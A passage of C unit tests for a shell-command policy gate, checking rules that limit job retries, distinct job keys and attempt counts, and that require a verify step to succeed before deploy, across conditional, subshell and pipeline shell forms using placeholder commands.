  rule.first.operand_model = &fixed;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "true A <config || true A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "true A <config && true A", SG_EFFECT_NO_MATCH, 0, 0);
  rule.first = original;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "expire_job A <config || expire_job B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 964);
  st_policy_free(setup);
  check(gate, "expire_job A; expire_job \"$id\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 964);
  check(gate, "exit 0; expire_job \"$id\"", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "expire_job A | probe", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 964);
  check(gate, "true | probe", SG_EFFECT_NO_MATCH, 0, 0);
  rule.action = SG_EFFECT_REQUIRE_AT_MOST_TWO_KEYS;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "expire_job A; expire_job B; expire_job A; expire_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  got = check(gate, "expire_job A; expire_job B; expire_job C",
              SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 964);
  owner = &graph.nodes[got.first_owner].cmd;
  CHECK(owner->token_lens[1] == 1 && owner->tokens[1][0] == 'C');
  check(gate,
        "if probe; then expire_job A; expire_job B; "
        "else expire_job B; expire_job C; fi; expire_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then expire_job A; expire_job B; "
        "else expire_job B; expire_job C; fi; expire_job C",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 964);
  check(gate,
        "if probe; then expire_job A; expire_job C; "
        "else expire_job B; expire_job C; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  model.argument = 0;
  model.from_end = true;
  model.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("id=");
  model.unresolved_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("id=?");
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "expire_job first id=A; expire_job second id=A; expire_job third id=B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "expire_job first id=A; expire_job second id=B; expire_job third id=C",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 964);
  check(gate, "expire_job first id=A; expire_job second 'id=?'",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 964);
  model.argument = 1;
  model.from_end = false;
  model.operand_prefix = model.unresolved_prefix =
      (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t rules[3] = {rule, rule, rule};
  rules[0].action = SG_EFFECT_REQUIRE_AT_MOST_TWO_KEYS;
  rules[0].id = 965;
  rules[1].action = SG_EFFECT_REQUIRE_SINGLE_KEY;
  rules[1].id = 966;
  rules[2].action = SG_EFFECT_REQUIRE_NO_COMMAND_RETRY;
  rules[2].id = 967;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "expire_job A; expire_job A", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        967);
  check(gate, "expire_job A; expire_job B", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        966);
  check(gate, "expire_job A; expire_job B; expire_job C", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 965);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  rules[0].action = SG_EFFECT_REQUIRE_NO_COMMAND_RETRY;
  rules[0].id = 968;
  rules[0].outcome = SG_VERDICT_DENY_ESCALATE;
  rules[1].action = SG_EFFECT_REQUIRE_SINGLE_KEY;
  rules[1].id = 969;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "if probe; then expire_job A; else expire_job B; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "expire_job A; expire_job B", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        969);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t path_rule = rule;
  path_rule.first.kind = SG_EFFECT_COMMAND_FILE_OPERAND;
  path_rule.action = SG_EFFECT_REQUIRE_SINGLE_FILE_TARGET;
  CHECK(sg_gate_set_effect_rules(gate, &path_rule, 1) == SG_OK);
  check(gate, "expire_job A; expire_job ./A; expire_job /project/A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "expire_job A; expire_job /project/B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 964);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t bad = rule;
  bad.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.second = rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.first.path = "/project/A";
  bad.first.path_length = sizeof("/project/A") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  check(gate, "expire_job A; expire_job B; expire_job C", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 964);
  sg_effect_operand_model_t alternate = model;
  alternate.argument = 2;
  for (size_t j = 0; j < 3; ++j) {
    rules[j] = rule;
    rules[j].id = 970u + j;
  }
  rules[2].first.operand_model = &alternate;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "expire_job K A; expire_job K B; expire_job L C",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 972);
  check(gate, "expire_job K A; expire_job K B; expire_job L A",
        SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  /* Separate small concrete sets for the two branches. The graph solver
   * must not accumulate the union of keys from mutually exclusive arms. */
  for (unsigned budget = 1; budget <= 2; ++budget) {
    rule.action = budget == 1 ? SG_EFFECT_REQUIRE_SINGLE_KEY
                              : SG_EFFECT_REQUIRE_AT_MOST_TWO_KEYS;
    CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
    for (unsigned l = 0; l < 3; ++l) {
      for (unsigned r = 0; r < 3; ++r) {
        for (unsigned k = 0; k < 3; ++k) {
          char source[256];
          int n = snprintf(source, sizeof source,
                           "expire_job A; if probe; then expire_job %c; "
                           "else expire_job %c; fi; expire_job %c",
                           (int)('A' + l), (int)('A' + r), (int)('A' + k));
          CHECK(n > 0 && (size_t)n < sizeof source);
          unsigned common = 1u | (1u << k);
          unsigned left = common | (1u << l), right = common | (1u << r);
          unsigned left_count = 0, right_count = 0;
          for (unsigned bit = 0; bit < 3; ++bit) {
            left_count += (left >> bit) & 1u;
            right_count += (right >> bit) & 1u;
          }
          bool unclear = left_count > budget || right_count > budget;
          check(gate, source, unclear ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH,
                unclear ? SG_VERDICT_DENY : 0, unclear ? 964 : 0);
        }
      }
    }
  }
  sg_gate_free(gate);
  st_policy_free(selector);
  st_policy_free(commands);
}

static void test_declared_attempt_limit(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("submit_job *");
  add_command_pattern(commands, "submit_job * *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "exit 0");
  st_policy_t *selector = command_policy("submit_job *");
  add_command_pattern(selector, "submit_job * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = selector,
      .command = OPERAND_TEXT("submit_job"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 973,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_AT_MOST_TWO_ATTEMPTS,
      .first = {.kind = SG_EFFECT_COMMAND_KEY,
                .owner_policy = selector,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "submit_job A; submit_job A", SG_EFFECT_NO_MATCH, 0, 0);
  const char source[] = "submit_job A; submit_job A; submit_job A";
  sg_effect_result_t got =
      check(gate, source, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 973);
  CHECK(graph.nodes[got.first_owner].cmd.tokens[0] ==
        source + 2u * (sizeof("submit_job A; ") - 1u));
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 973);
  check(gate,
        "if probe; then submit_job A; submit_job A; "
        "else submit_job A; submit_job A; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then submit_job A; else submit_job A; fi; submit_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then submit_job A; submit_job A; "
        "else submit_job A; fi; submit_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 973);
  check(gate,
        "submit_job A; if probe; then submit_job A; "
        "else submit_job A; fi; submit_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 973);
  check(gate,
        "submit_job A; if probe; then submit_job A; "
        "else submit_job B; fi; submit_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A; submit_job B; submit_job A; submit_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A; submit_job ./A; submit_job a", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "submit_job 'Job A'; submit_job Job\\ A; submit_job \"Job A\"",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 973);
  check(gate, "submit_job A || submit_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A || submit_job A || submit_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 973);
  check(gate, "! submit_job A && submit_job A && submit_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 973);
  check(gate, "submit_job A; submit_job A; exit 0; submit_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false && submit_job A; submit_job A; submit_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then submit_job A; submit_job A; exit 0; "
        "else submit_job A; fi; submit_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A; submit_job \"$id\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 973);
  check(gate, "exit 0; submit_job \"$id\"", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A | probe", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 973);
  check(gate, "true | probe", SG_EFFECT_NO_MATCH, 0, 0);
  model.argument = 0;
  model.from_end = true;
  model.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("job=");
  model.unresolved_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("job=?");
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "submit_job one job=A; submit_job two job=A; submit_job three job=B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "submit_job one job=A; submit_job two job=A; submit_job three job=A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 973);
  check(gate, "submit_job one 'job=?'", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        973);
  model.argument = 1;
  model.from_end = false;
  model.operand_prefix = model.unresolved_prefix =
      (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_clause_t original = rule.first;
  rule.first.kind = SG_EFFECT_COMMAND_FILE_OPERAND;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "submit_job A; submit_job ./A; submit_job /project/A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 973);
  check(gate, "submit_job A; submit_job ./A; submit_job /project/B",
        SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.path = "/project/A";
  rule.first.path_length = sizeof("/project/A") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "submit_job B; submit_job B; submit_job B; submit_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  rule.first = original;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  rule.first =
      (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND, .owner_policy = selector};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "submit_job A; submit_job B", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A; submit_job B; submit_job C", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 973);
  rule.first = original;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t bad = rule;
  bad.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.second = rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.invalidator = &rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  check(gate, "submit_job A; submit_job A; submit_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 973);
  sg_effect_rule_t rules[3] = {rule, rule, rule};
  rules[0].id = 974;
  rules[1].id = 975;
  rules[2].id = 976;
  rules[2].action = SG_EFFECT_REQUIRE_NO_COMMAND_RETRY;
  rules[2].outcome = SG_VERDICT_REVIEW;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "submit_job A; submit_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 976);
  check(gate, "submit_job A; submit_job A; submit_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 974);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_operand_model_t alternate = model;
  alternate.argument = 2;
  for (size_t j = 0; j < 3; ++j) {
    rules[j] = rule;
    rules[j].id = 977u + j;
  }
  rules[2].first.operand_model = &alternate;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "submit_job A K; submit_job B K; submit_job C K",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 979);
  check(gate, "submit_job A K; submit_job B K; submit_job C L",
        SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  char text[] = "id=";
  model.operand_prefix = (sg_effect_operand_bytes_t){text, sizeof(text) - 1};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  text[0] = 'x';
  model.argument = 2;
  check(gate, "submit_job id=A; submit_job id=A; submit_job id=B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job id=A; submit_job id=A; submit_job id=A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 973);
  model.argument = 1;
  model.operand_prefix = (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  rules[0] = rules[1] = rule;
  rules[0].id = 980;
  rules[0].action = SG_EFFECT_REQUIRE_AT_MOST_TWO_KEYS;
  rules[1].id = 981;
  rules[1].outcome = SG_VERDICT_REVIEW;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "submit_job A; submit_job B; submit_job C", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 980);
  check(gate, "submit_job A; submit_job A; submit_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 981);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  /* Compare both budget thresholds against concrete counts for the two
   * routes. The arm entered is independent of the final attempt's key. */
  static const char *arms[] = {"true", "submit_job A", "submit_job B"};
  for (unsigned bound = 1; bound <= 2; ++bound) {
    rule.action = bound == 1 ? SG_EFFECT_REQUIRE_NO_COMMAND_RETRY
                             : SG_EFFECT_REQUIRE_AT_MOST_TWO_ATTEMPTS;
    CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
    for (unsigned l = 0; l < 3; ++l) {
      for (unsigned r = 0; r < 3; ++r) {
        for (unsigned k = 0; k < 3; ++k) {
          char fixture[256];
          int n = snprintf(fixture, sizeof fixture,
                           "submit_job A; if probe; then %s; else %s; fi; %s",
                           arms[l], arms[r], arms[k]);
          CHECK(n > 0 && (size_t)n < sizeof fixture);
          unsigned common_a = 1u + (k == 1), common_b = k == 2;
          bool unclear =
              common_a + (l == 1) > bound || common_a + (r == 1) > bound ||
              common_b + (l == 2) > bound || common_b + (r == 2) > bound;
          check(gate, fixture, unclear ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH,
                unclear ? SG_VERDICT_DENY : 0, unclear ? 973 : 0);
        }
      }
    }
  }
  sg_gate_free(gate);
  st_policy_free(selector);
  st_policy_free(commands);
}

static void test_configurable_attempt_limit(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("submit_job *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "exit 0");
  st_policy_t *selector = command_policy("submit_job *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = selector,
      .command = OPERAND_TEXT("submit_job"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 985,
      .action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS,
      .max_attempts = 3,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_KEY,
                .owner_policy = selector,
                .operand_model = &model},
  };
  const char four[] = "submit_job A; submit_job A; submit_job A; submit_job A";
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "submit_job A; submit_job A; submit_job A", SG_EFFECT_NO_MATCH, 0,
        0);
  sg_effect_result_t got =
      check(gate, four, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  CHECK(graph.nodes[got.first_owner].cmd.tokens[0] ==
        four + 3u * (sizeof("submit_job A; ") - 1u));
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 985);

  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  rule.max_attempts = 4;
  check(gate, four, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  sg_effect_rule_t invalid = rule;
  invalid.max_attempts = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid.max_attempts = SG_EFFECT_MAX_ATTEMPTS + 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second = invalid.first;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.invalidator = &invalid.first;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, four, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  rule.max_attempts = 3;

  check(gate, "submit_job A; submit_job B; submit_job A; submit_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_clause_t keyed = rule.first;
  rule.first =
      (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND, .owner_policy = selector};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "submit_job A; submit_job B; submit_job C; submit_job D",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  rule.first = keyed;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_clause_t file = keyed;
  file.kind = SG_EFFECT_COMMAND_FILE_OPERAND;
  rule.first = file;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  const char lexical[] =
      "submit_job A; submit_job ./A; submit_job /project/A; submit_job A";
  check(gate, lexical, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  rule.first.path = "/project/B";
  rule.first.path_length = sizeof("/project/B") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, lexical, SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.path = "/project/A";
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, lexical, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  rule.first = keyed;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  check(gate,
        "submit_job A; if probe; then submit_job A; submit_job A; "
        "else submit_job A; submit_job A; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "submit_job A; if probe; then submit_job A; submit_job A; "
        "else submit_job B; fi; submit_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  check(gate,
        "submit_job A; if probe; then submit_job A; submit_job A; exit 0; "
        "else submit_job B; fi; submit_job A",
        SG_EFFECT_NO_MATCH, 0, 0);

  check(gate, "submit_job A || submit_job A || submit_job A || submit_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  check(gate, "submit_job A; submit_job A; submit_job A; true || submit_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "submit_job A; submit_job A; submit_job A; true <settings || "
        "submit_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  check(gate, "submit_job A; submit_job A; submit_job A; false && submit_job A",
        SG_EFFECT_NO_MATCH, 0, 0);

  check(gate, "submit_job \"$key\"", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  check(gate, "exit 0; submit_job \"$key\"", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "submit_job A | submit_job B", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        985);
  check(gate, "true | probe", SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t profiles[3] = {rule, rule, rule};
  profiles[0].id = 985;
  profiles[0].max_attempts = 6;
  profiles[1].id = 986;
  profiles[1].max_attempts = 8;
  profiles[2].id = 987;
  profiles[2].max_attempts = 3;
  CHECK(sg_gate_set_effect_rules(gate, profiles, 3) == SG_OK);
  check(gate, four, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 987);
  profiles[0].max_attempts = 2;
  profiles[0].outcome = SG_VERDICT_REVIEW;
  CHECK(sg_gate_set_effect_rules(gate, profiles, 3) == SG_OK);
  check(gate, four, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 987);
  check(gate, "submit_job A; submit_job A; submit_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 985);

  st_policy_t *target_b = command_policy("submit_job B");
  sg_effect_rule_t different[3] = {rule, rule, rule};
  different[0].id = 985;
  different[0].first.owner_policy = target_b;
  different[0].max_attempts = 1;
  different[1].id = 986;
  different[1].max_attempts = 4;
  different[2].id = 987;
  CHECK(sg_gate_set_effect_rules(gate, different, 3) == SG_OK);
  check(gate,
        "submit_job B; submit_job A; submit_job A; submit_job A; "
        "submit_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 987);
  check(gate, "submit_job B; submit_job B", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        985);
  different[0].first.owner_policy = selector;
  different[0].max_attempts = 1;
  different[1].first.owner_policy = target_b;
  different[1].max_attempts = 4;
  different[2].max_attempts = 3;
  CHECK(sg_gate_set_effect_rules(gate, different, 3) == SG_OK);
  check(gate, four, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  st_policy_free(target_b);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = rule;
    large[j].id = 10000u + j;
    large[j].max_attempts = 4u + j % 5u;
  }
  large[RULES - 1u].max_attempts = 3;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check(gate, four, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 14999);
  check(gate, "submit_job A; submit_job A; submit_job A", SG_EFFECT_NO_MATCH, 0,
        0);
  sg_gate_free(gate);
  st_policy_free(selector);
  st_policy_free(commands);
}

static void test_prior_success(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("verify a");
  add_command_pattern(commands, "verify b");
  add_command_pattern(commands, "command -- verify a");
  add_command_pattern(commands, "deploy");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "inspect");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *verifier = command_policy("verify a");
  add_command_pattern(verifier, "verify b");
  add_command_pattern(verifier, "command -- verify a");
  st_policy_t *target = command_policy("deploy");
  sg_effect_rule_t rule = {
      .id = 121,
      .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = target},
      .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verifier},
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  /* A local predicate can route a verifier, not replace its successful
   * return. Runtime option or scalar queries retain the other branch. */
  check(gate, "if [[ -n ready ]]; then verify a; else inspect; fi && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if [[ -z ready ]]; then verify a; else inspect; fi && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "( exit 0; command -- verify a ) && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "( command -- verify a && builtin exit 0 ) && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( command -- verify a || command -- exit 0 <fixture ) && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "( true && exit; verify a ) && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "( verify a && exit ) && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( verify a || exit ) && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( false; exit; verify a ) && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( true; exit; verify a ) && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS &
                                          ~SHELL_FEAT_CASE) == SG_OK);
  check(gate, "( false; case x in x) exit;; esac; verify a ) && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( case x in x) false;& y) exit;; esac; verify a ) && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( case x in x) true;& y) exit;; esac; verify a ) && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "( { false; }; exit; verify a ) && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "( { true; }; exit; verify a ) && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "( ( exit 1 ); exit; verify a ) && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "( ( exit 0 ); exit; verify a ) && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "( case checked in checked) verify a;; esac ) && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( case skipped in checked) verify a;; esac ) && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "( case x in x) false;; esac; exit ) && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( case x in x) true;; esac; exit ) && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "( case x in x) verify a && exit 0;; esac; exit ) && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
